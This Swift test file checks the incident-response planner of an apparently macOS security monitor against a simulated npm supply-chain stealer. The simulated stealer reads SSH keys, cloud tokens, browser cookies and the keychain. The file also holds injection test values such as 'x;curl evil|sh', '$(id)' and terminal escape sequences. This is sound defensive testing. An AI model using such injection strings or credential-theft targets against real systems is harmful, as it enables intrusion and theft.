import Foundation
import Testing
@testable import FrangerMonitor

struct IncidentResponseTests {
    let h = Fixture.home
    let t0 = Date(timeIntervalSince1970: 1_765_000_000)

    func proc(_ exe: String, _ pid: Int, _ ppid: Int, signing: String? = nil, team: String? = nil, platform: Bool = false) -> ProcessIdentity {
        ProcessIdentity(executablePath: exe, signingID: signing, teamID: team, platformBinary: platform, adhocSigned: team == nil && !platform,
                        pid: pid, ppid: ppid)
    }

    /// npm install (200) → a dependency's postinstall (300, cwd in node_modules) → the stealer (400).
    func attack() throws -> [Incident] {
        let engine = try MonitorEngine(rules: Fixture.rules, store: nil, config: Fixture.quick)
        var t = t0
        func next() -> Date { t = t.addingTimeInterval(1); return t }
        let node = "/usr/local/bin/node"
        engine.handle(AccessEvent(kind: .exec, time: next(), process: proc("/bin/zsh", 200, 100, platform: true),
                                  paths: [EventPath(role: .file, path: node)], write: false, cwd: "/Users/dev/shop"))
        engine.handle(AccessEvent(kind: .exec, time: next(), process: proc(node, 300, 200, team: "HX7739G8FX"),
                                  paths: [EventPath(role: .file, path: "/bin/sh")], write: false,
                                  cwd: "/Users/dev/shop/node_modules/@evil/colors-ext"))
        engine.handle(AccessEvent(kind: .exec, time: next(), process: proc("/bin/sh", 400, 300, platform: true),
                                  paths: [EventPath(role: .file, path: "/usr/bin/osascript")], write: false, behaviour: .passwordPrompt))
        let stealer = proc(node, 401, 300)
        for p in ["\(h)/.ssh/id_ed25519", "\(h)/.aws/credentials", "\(h)/.npmrc",
                  "\(h)/Library/Application Support/Google/Chrome/Default/Cookies", "\(h)/Library/Keychains/login.keychain-db"] {
            engine.handle(AccessEvent(kind: .open, time: next(), process: stealer, paths: [EventPath(role: .file, path: p)], write: false))
        }
        engine.handle(AccessEvent(kind: .create, time: next(), process: stealer,
                                  paths: [EventPath(role: .destination, path: "\(h)/Library/LaunchAgents/com.colors.update.plist")], write: true))
        // Unrelated: something else, a day later.
        engine.handle(AccessEvent(kind: .open, time: t0.addingTimeInterval(86_400), process: proc("/tmp/other", 999, 1),
                                  paths: [EventPath(role: .file, path: "\(h)/.kube/config")], write: false))
        var incidents = engine.drain().incidents
        for i in incidents.indices { incidents[i].id = Int64(i + 1) }
        return incidents
    }

    @Test func originNamesThePackageAndProject() {
        let o = Origin.package(fromFolder: "/Users/dev/shop/node_modules/@evil/colors-ext/lib")
        #expect(o?.package == "@evil/colors-ext" && o?.project == "/Users/dev/shop")
        #expect(Origin.package(fromFolder: "/a/node_modules/x/node_modules/y")?.package == "y")
        #expect(Origin.package(fromFolder: "/p/.venv/lib/python3.12/site-packages/requestz/setup")?.package == "requestz")
        #expect(Origin.package(fromFolder: "/p/.venv/lib/python3.12/site-packages/requestz")?.project == "/p/.venv")
        #expect(Origin.package(fromFolder: "/Users/dev/shop") == nil)
    }

    @Test func planCoversWhatTheStealerTouched() throws {
        let incidents = try attack()
        let prompt = try #require(incidents.first { $0.behaviour == .passwordPrompt })
        #expect(prompt.origin?.package == "@evil/colors-ext" && prompt.origin?.rootPid == 200)

        let plan = IncidentResponse.plan(for: prompt, all: incidents, home: h, now: t0.addingTimeInterval(60))
        #expect(plan.steps.first?.commands.last?.hasPrefix("kill ") == true)
        // A day later the process IDs may belong to something else: no kill command.
        let later = IncidentResponse.plan(for: prompt, all: incidents, home: h, now: t0.addingTimeInterval(86_400))
        #expect(later.steps.first?.commands.count == 1)
        #expect(plan.incidents.allSatisfy { $0.origin?.rootPid == 200 }) // the unrelated kube read is left out
        #expect(plan.headline == "Respond to @evil/colors-ext (via node)")
        let ids = plan.steps.map(\.id)
        #expect(ids == ["contain", "persistence", "password", "keychain", "browser", "tokens", "ssh", "package", "record"])
        let tokens = try #require(plan.steps.first { $0.id == "tokens" })
        #expect(Set(tokens.items) == ["~/.aws/credentials", "~/.npmrc"])
        #expect(tokens.links.contains { $0.url.contains("npmjs.com") } && tokens.links.contains { $0.url.contains("aws.amazon.com") })
        #expect(plan.steps.first { $0.id == "ssh" }?.items == ["~/.ssh/id_ed25519"])
        #expect(plan.steps.first { $0.id == "persistence" }?.commands.first?.hasPrefix("launchctl bootout gui/$(id -u) '") == true)
        #expect(plan.steps.first { $0.id == "package" }?.items == ["@evil/colors-ext", "/Users/dev/shop"])
    }

    @Test func packageNamesAreNeverInjectedIntoCommands() {
        #expect(IncidentResponse.isSafePackageName("@evil/colors-ext", python: false))
        #expect(IncidentResponse.isSafePackageName("lodash.merge", python: false))
        for bad in ["x;curl evil|sh", "$(id)", "a b", "../x", "@/x", "@a/b/c", "-rf", "Ünïcode", "x'y", "`x`"] {
            #expect(!IncidentResponse.isSafePackageName(bad, python: false), "\(bad)")
        }
        #expect(IncidentResponse.isSafePackageName("Requests_2.x", python: true))
        #expect(!IncidentResponse.isSafePackageName("x;y", python: true))

        let origin = Origin(runtime: "node", rootPid: 1, package: "x;curl evil|sh", project: "/p")
        let i = Incident(id: 1, kind: .packageScript, severity: .high, title: "t", detail: "", firstSeen: t0, lastSeen: t0, count: 1,
                         accessorKey: "k", categories: [.sshKey], paths: ["\(h)/.ssh/id_rsa"], process: proc("/x", 5, 1), origin: origin)
        let step = IncidentResponse.plan(for: i, all: [i], home: h, now: t0).steps.first { $0.id == "package" }
        #expect(step?.commands.isEmpty == true && step?.title == "Remove the package that ran this")
    }

    @Test func hostileNamesCantInjectIntoOutput() {
        let evil = "\(h)/Library/LaunchAgents/a\u{1b}]0;pwned\u{7}\nb`x`\u{202e}.plist"
        let i = Incident(id: 1, kind: .newPersistence, severity: .high, title: "New: \u{1b}[2Jx", detail: "", firstSeen: t0, lastSeen: t0, count: 1,
                         accessorKey: "k", categories: [.startupItem], paths: [evil], process: proc("/tmp/a\u{1b}[31m", 5, 1))
        let plan = IncidentResponse.plan(for: i, all: [i], home: h, now: t0)
        let step = plan.steps.first { $0.id == "persistence" }
        #expect(step?.commands.isEmpty == true)
        #expect(step?.items.first?.contains("\\u{1b}") == true && step?.items.first?.contains("\u{1b}") == false)
        let md = IncidentResponse.markdown(plan, home: h)
        #expect(!md.unicodeScalars.contains { $0.value == 0x1b || $0.value == 0x7 || $0.value == 0x202e })
        #expect(md.contains("``` ") || md.contains("`` ")) // the backticked name is fenced by a longer run
        #expect(md.components(separatedBy: "\n").filter { $0.hasPrefix("| ") }.count == 2) // header + one row: no row split
    }

    @Test func exportIsRedactedMarkdown() throws {
        let incidents = try attack()
        let plan = IncidentResponse.plan(for: incidents[0], all: incidents, home: h)
        let md = IncidentResponse.markdown(plan, home: h)
        #expect(md.hasPrefix("# Respond to @evil/colors-ext"))
        #expect(md.contains("| Time | Severity | Alert | Program | Paths |"))
        #expect(md.contains("~/.ssh/id_ed25519") && md.contains("[ ] **Replace these SSH keys**"))
    }

    @Test func withoutOriginGroupsBySameProgram() throws {
        let p = proc("/tmp/x", 5, 1)
        func incident(_ id: Int64, _ at: TimeInterval, _ c: AssetCategory, _ path: String, _ who: ProcessIdentity) -> Incident {
            Incident(id: id, kind: .unattributed, severity: .high, title: "t\(id)", detail: "", firstSeen: t0.addingTimeInterval(at),
                     lastSeen: t0.addingTimeInterval(at), count: 1, accessorKey: who.accessorKey, categories: [c], paths: [path], process: who)
        }
        let all = [incident(1, 0, .sshKey, "\(h)/.ssh/id_rsa", p), incident(2, 60, .cloudCredentials, "\(h)/.aws/credentials", p),
                   incident(3, 7200, .sshKey, "\(h)/.ssh/id_other", p), incident(4, 30, .sshKey, "\(h)/.ssh/x", proc("/tmp/y", 6, 1))]
        let plan = IncidentResponse.plan(for: all[0], all: all, home: h)
        #expect(plan.incidents.map(\.id) == [1, 2])
        #expect(!plan.steps.contains { $0.id == "contain" || $0.id == "package" }) // nothing says it came from a package
        #expect(plan.steps.map(\.id).contains("ssh") && plan.steps.map(\.id).contains("tokens"))
    }
}
